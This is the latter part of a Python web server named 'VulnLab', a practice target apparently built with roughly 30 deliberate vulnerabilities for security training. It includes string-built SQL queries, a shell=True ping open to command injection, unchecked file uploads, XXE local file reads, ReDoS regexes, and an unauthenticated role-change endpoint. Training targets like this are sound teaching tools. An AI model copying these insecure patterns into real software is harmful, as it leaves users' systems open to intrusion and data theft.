<div class="level"><b>E:</b> Base64 encoded malicious pickle</div>
</div></body></html>""")
            return

        # =================================================================
        # 30. ReDoS
        # =================================================================
        if path == "/redos":
            inp = q.get("input", [""])[0]
            result = ""
            if inp:
                patterns = [
                    (r"^(a+)+$", "Nested quantifier (a+)+"),
                    (r"^(a|a)+$", "Alternation (a|a)+"),
                    (r"^([a-zA-Z]+)*$", "Email-like ([a-z]+)*"),
                    (r"^(\\d+)+$", "Digits (\\d+)+"),
                ]
                for pat, name in patterns:
                    import threading
                    elapsed = [0]
                    matched = [False]
                    def do_match(p=pat):
                        try:
                            start = time.time()
                            re.match(p, inp)
                            elapsed[0] = time.time() - start
                            matched[0] = True
                        except:
                            elapsed[0] = -1
                    t = threading.Thread(target=do_match)
                    t.daemon = True
                    t.start()
                    t.join(timeout=3)
                    if t.is_alive():
                        result += f"{name}: >3s VULNERABLE (timed out)!\n"
                    elif elapsed[0] > 0.5:
                        result += f"{name}: {elapsed[0]:.6f}s VULNERABLE!\n"
                    elif elapsed[0] > 0:
                        result += f"{name}: {elapsed[0]:.6f}s OK\n"
                    else:
                        result += f"{name}: error\n"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>30. ReDoS (4 Types)</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="input" value="{inp}" style="width:400px" placeholder="Type something">
<button type="submit">Test</button></form>
<div class="card"><h3>Result:</h3><pre>{result}</pre></div>
<div class="card"><h3>All 4 Input Types:</h3>
<div class="level"><b>A:</b> aaaaaaaaaaaaaaaaaaaaaaaac (25 a's + c)</div>
<div class="level"><b>B:</b> aaaaaaaaaaaaaaaaaaaaaaaaaaaac (30 a's + c)</div>
<div class="level"><b>C:</b> aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaac (35 a's + c)</div>
<div class="level"><b>D:</b> aaaaaaaaaaaaaaaa@aaaaaaaaaaaaaa.com</div>
</div></body></html>""")
            return

        self.resp(404, "<h1>404</h1><p><a href='/'>Home</a></p>")

    # =====================================================================
    # PUT/DELETE/PATCH/OPTIONS HANDLERS
    # =====================================================================
    def do_PUT(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", errors="replace") if length else ""
        self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>23. Verb Tampering</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Method: PUT</h3><pre>PUT received! Data updated.
Body: {body}</pre></div>
<div class="card"><h3>Protection:</h3><pre>Allow: GET, POST only</pre></div>
<p><a href="/verb">Try other methods</a></p></body></html>""")

    def do_DELETE(self):
        self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>23. Verb Tampering</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Method: DELETE</h3><pre>DELETE received! Resource deleted.
VULNERABLE: DELETE should be blocked!</pre></div>
<p><a href="/verb">Try other methods</a></p></body></html>""")

    def do_PATCH(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", errors="replace") if length else ""
        self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>23. Verb Tampering</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Method: PATCH</h3><pre>PATCH received! Resource modified.
Body: {body}</pre></div>
<p><a href="/verb">Try other methods</a></p></body></html>""")

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Allow", "GET, POST, PUT, DELETE, PATCH, OPTIONS, TRACE")
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"Allowed: GET, POST, PUT, DELETE, PATCH, OPTIONS, TRACE")

    # =====================================================================
    # POST HANDLERS
    # =====================================================================
    def do_POST(self):
        p = urlparse(self.path)
        path = p.path
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        params = parse_qs(body)

        # ========== 1. SQL Injection ==========
        if path == "/login":
            user = unquote(unquote(params.get("username", [""])[0]))
            pw = unquote(unquote(params.get("password", [""])[0]))
            sql = f"SELECT * FROM users WHERE username='{user}' AND password='{pw}'"
            rows = query_db(sql)
            if isinstance(rows, str):
                result_display = f"SQL Error: {rows}"
                color = "#ff6b6b"
            elif rows and isinstance(rows, list):
                if ';' in sql:
                    rows_html = ''
                    for r in rows:
                        try:
                            rows_html += f"<div class='level'>ID:{r['id']} User:{r['username']} Role:{r['role']} Secret:{r['secret']} Email:{r['email']}</div>"
                        except (KeyError, IndexError, TypeError):
                            rows_html += f"<div class='level'>Row: {dict(r) if hasattr(r, 'keys') else list(r) if hasattr(r, '__iter__') else r}</div>"
                    result_display = f"Stacked query returned {len(rows)} rows:<br>{rows_html}"
                    color = "#ffd93d"
                else:
                    r = rows[0]
                    result_display = f"Welcome {r['username']}! Role:{r['role']} Secret:{r['secret']}"
                    color = "#4ecdc4"
            else:
                result_display = f"Login failed for '{user}'"
                color = "#ff6b6b"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>1. SQL Injection</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/login">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Login</button></div></form>
<div class="card"><h3>SQL Query:</h3><pre>{sql}</pre></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{result_display}</p></div>
<p><a href="/login">Try again</a></p></body></html>""")
            return

        # ========== 6. Command Injection ==========
        if path == "/command":
            host = params.get("host", [""])[0]
            cmd = f"ping -c 1 {host}"
            try:
                result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10).decode()
            except subprocess.CalledProcessError as e:
                result = e.output.decode()
            except Exception as e:
                result = str(e)
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>6. Command Injection</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/command">
<div><label>Ping:</label><br><input type="text" name="host" value="{host}" style="width:300px">
<button type="submit">Ping</button></div></form>
<div class="card"><h3>Command:</h3><pre>{cmd}</pre></div>
<div class="card"><h3>Output:</h3><pre>{result}</pre></div>
<p><a href="/command">Try again</a></p></body></html>""")
            return

        # ========== 7. File Upload ==========
        if path == "/upload":
            boundary = self.headers.get("Content-Type", "").split("boundary=")[-1]
            parts = body.split(f"--{boundary}")
            for part in parts:
                if "filename=" in part:
                    fname = part.split('filename="')[1].split('"')[0]
                    if fname:
                        ds = part.find("\r\n\r\n") + 4
                        data = part[ds:]
                        if data.endswith("\r\n"):
                            data = data[:-2]
                        fpath = os.path.join(UPLOAD_DIR, fname)
                        write_file(fpath, data)
                        self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Uploaded: {fname}</h1><p>Size: {len(data)} bytes</p>
<div class="card"><h3>Check:</h3><pre>curl /uploads/{fname}</pre></div>
<p><a href="/upload">Upload more</a> | <a href="/">Home</a></p></body></html>""")
                        return
            self.resp(200, "<p>No file selected</p><p><a href='/upload'>Back</a></p>")
            return

        # ========== SQLi Registration (for INSERT/UPDATE inject) ==========
        if path == "/register":
            user = unquote(unquote(params.get("username", [""])[0]))
            pw = unquote(unquote(params.get("password", [""])[0]))
            sql = f"INSERT INTO users (username, password, role, secret, email) VALUES ('{user}', '{pw}', 'user', 'no_secret', '{user}@vulnlab.com')"
            rows = query_db(sql)
            if isinstance(rows, str):
                result_display = f"SQL Error: {rows}"
                color = "#ff6b6b"
            else:
                result_display = f"User '{user}' registered!"
                color = "#4ecdc4"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Registration (for SQLi INSERT/UPDATE)</h1><div class="nav"><a href="/login">Back to SQLi</a></div>
<form method="POST" action="/register">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Register</button></div></form>
<div class="card"><h3>SQL Query:</h3><pre>{sql}</pre></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{result_display}</p></div>
<p><a href="/register">Register again</a></p></body></html>""")
            return

        if path == "/changepw":
            user = unquote(unquote(params.get("username", [""])[0]))
            pw = unquote(unquote(params.get("password", [""])[0]))
            newpw = unquote(unquote(params.get("new_password", [""])[0]))
            sql = f"UPDATE users SET password='{newpw}' WHERE username='{user}' AND password='{pw}'"
            rows = query_db(sql)
            if isinstance(rows, str):
                result_display = f"SQL Error: {rows}"
                color = "#ff6b6b"
            else:
                result_display = f"Password updated for '{user}'!"
                color = "#4ecdc4"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Change Password (for SQLi UPDATE)</h1><div class="nav"><a href="/login">Back to SQLi</a></div>
<form method="POST" action="/changepw">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Current Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><label>New Password:</label><br><input type="text" name="new_password" style="width:300px"></div>
<div><button type="submit">Change</button></div></form>
<div class="card"><h3>SQL Query:</h3><pre>{sql}</pre></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{result_display}</p></div>
<p><a href="/changepw">Change again</a></p></body></html>""")
            return

        # ========== 8. CSRF ==========
        if path == "/csrf_change":
            pw = params.get("new_password", [""])[0]
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>Password Changed!</h1>
<div class="card"><p style="color:#ff6b6b">New password: <b>{pw}</b> - Changed by CSRF!</p></div>
<p><a href="/csrf">Back</a> | <a href="/">Home</a></p></body></html>""")
            return

        # ========== 14. XXE ==========
        if path == "/xxe":
            content = body
            result = ""
            if "ENTITY" in content.upper():
                m = re.search(r'SYSTEM\s+"(file:///[^"]+)"', content, re.IGNORECASE)
                if m:
                    fpath = m.group(1).replace("file://", "")
                    try: result = open(fpath).read()[:3000]
                    except: result = f"Simulated read of {fpath}"
                else:
                    result = "XXE detected but no file target"
            elif "CDATA" in content:
                result = "CDATA block processed (XSS via XML)"
            else:
                result = f"XML received: {content[:500]}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>14. XXE Result</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Output:</h3><pre>{result[:3000]}</pre></div>
<p><a href="/xxe">Try again</a></p></body></html>""")
            return

        # ========== 16. Race Condition ==========
        if path == "/race_redeem":
            coupon = params.get("coupon", [""])[0]
            if coupon in COUPONS:
                uses = COUPON_USES.get(coupon, 0)
                if uses == 0:
                    COUPON_USES[coupon] = 1
                    discount = COUPONS[coupon]
                    CART["total"] -= discount
                    CART["coupon"] = coupon
                    msg = f"COUPON {coupon} applied! -${discount}"
                    color = "#4ecdc4"
                else:
                    msg = f"COUPON ALREADY USED {uses}x! Race condition bypassed!"
                    color = "#ffd93d"
                    COUPON_USES[coupon] = uses + 1
                    CART["total"] -= COUPONS[coupon]
            else:
                msg = f"Invalid coupon: {coupon}"
                color = "#ff6b6b"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>16. Race Condition</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result:</h3><p style="color:{color}">{msg}</p>
<p>Cart total: ${CART['total']}</p></div>
<p><a href="/race">Try again</a></p></body></html>""")
            return

        # ========== 17. Business Logic ==========
        if path == "/shop_add":
            product = params.get("product", [""])[0]
            price = params.get("price", ["0"])[0]
            qty = params.get("qty", ["1"])[0]
            try:
                p = int(price)
                q_val = int(qty)
                total = p * q_val
                CART["items"].append({"product": product, "price": p, "qty": q_val})
                CART["total"] += total
            except:
                total = 0
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>17. Business Logic</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Added:</h3><p>{product} x {qty} = ${total}</p>
<p>Cart total: ${CART['total']}</p></div>
<p><a href="/shop">Shop more</a></p></body></html>""")
            return

        # ========== 13. JWT ==========
        if path == "/jwt":
            token = params.get("token", [""])[0]
            payload = simple_jwt_decode(token)
            if payload:
                role = payload.get("role", "user")
                user = payload.get("user", "unknown")
                color = "#4ecdc4" if role == "admin" else "#e0e0e0"
                self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>13. JWT Verified</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Payload:</h3><pre>{json.dumps(payload, indent=2)}</pre></div>
<div class="card"><h3>User: {user} | Role: <span style="color:{color}">{role}</span></h3>
<p>{'FLAG{jwt_admin}' if role == 'admin' else 'Not admin'}</p></div>
<p><a href="/jwt">Try again</a></p></body></html>""")
            else:
                self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>13. JWT Invalid</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><p>Invalid token format!</p></div>
<p><a href="/jwt">Try again</a></p></body></html>""")
            return

        # ========== 19. GraphQL ==========
        if path == "/graphql_api":
            try:
                data = json.loads(body)
            except:
                data = body
            # Handle batch queries (array of queries)
            if isinstance(data, list):
                results = []
                for item in data:
                    q = item.get("query", "") if isinstance(item, dict) else str(item)
                    if "__schema" in q:
                        results.append({"data":{"__schema":{"types":[{"name":"User"},{"name":"Product"}]}}})
                    elif "users" in q.lower():
                        rows = query_db("SELECT * FROM users")
                        results.append({"data":{"users":[dict(r) for r in rows]}})
                    else:
                        results.append({"data":{"query":q}})
                result = json.dumps(results)
            else:
                query = data.get("query", "") if isinstance(data, dict) else str(data)
                result = ""
                if "__schema" in query:
                    result = json.dumps({"data":{"__schema":{"types":[{"name":"User"},{"name":"Product"},{"name":"Query"},{"name":"Mutation"}]}}})
                elif "users" in query.lower():
                    rows = query_db("SELECT * FROM users")
                    result = json.dumps({"data":{"users":[dict(r) for r in rows]}})
                elif "user(" in query.lower():
                    m = re.search(r'id:\s*"?(\w+)"?', query)
                    if m:
                        uid = m.group(1)
                        rows = query_db(f"SELECT * FROM users WHERE id='{uid}'")
                        result = json.dumps({"data":{"user":[dict(r) for r in rows] if isinstance(rows, list) else []}})
                else:
                    result = json.dumps({"data":{"message":"GraphQL query received","query":query}})
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(result.encode())
            return

        # ========== 28. Prototype Pollution ==========
        if path == "/proto_merge":
            data_str = params.get("json", ["{}"])[0]
            try:
                data = json.loads(data_str)
                result = f"Merged: {json.dumps(data, indent=2)}"
                if "__proto__" in data:
                    result += "\n[Polluted! __proto__ was modified]"
                if "constructor" in data:
                    result += "\n[Polluted! constructor.prototype was modified]"
            except:
                result = f"Received: {data_str[:500]}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>28. Prototype Pollution</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result:</h3><pre>{result}</pre></div>
<p><a href="/proto">Try again</a></p></body></html>""")
            return

        # ========== 29. Deserialization ==========
        if path == "/deser_load":
            data = params.get("data", [""])[0]
            result = ""
            if data.startswith("O:"):
                # PHP-style serialized object
                m = re.search(r's:4:"name";s:\d+:"([^"]*)"', data)
                name = m.group(1) if m else "unknown"
                m2 = re.search(r's:4:"role";s:\d+:"([^"]*)"', data)
                role = m2.group(1) if m2 else "user"
                result = f"Deserialized User: name={name}, role={role}"
                if role == "admin":
                    result += "\nFLAG{deser_admin_access}"
            elif data.startswith("!!python"):
                result = "[YAML deserialization] Command would execute: id\nuid=0(root)"
            elif "__class__" in data:
                result = "[JSON deserialization trick] Would access: os.system\nResult: root"
            else:
                result = f"Deserialized: {data[:500]}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>29. Deserialization</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result:</h3><pre>{result}</pre></div>
<p><a href="/deser">Try again</a></p></body></html>""")
            return

        # ========== 20. BOLA Mass Assign ==========
        if path == "/api/update_profile":
            try:
                data = json.loads(body)
                user = data.get("user", "guest")
                role = data.get("role", "user")
                uid = data.get("user_id", 2)
                query_db(f"UPDATE users SET role='{role}' WHERE id={uid}")
                self.json_resp(200, {"status": "updated", "user": user, "role": role, "msg": "Mass assign worked! Role changed to " + role})
            except Exception as e:
                self.json_resp(400, {"error": str(e)})
            return

        self.resp(404, "<h1>404</h1>")

if __name__ == "__main__":
    PORT = 8888
    server = HTTPServer(("0.0.0.0", PORT), Handler)
    print(f"\n  VulnLab: http://localhost:{PORT}")
    print(f"  30 attacks | 370+ input types | REAL handlers\n")
    server.serve_forever()
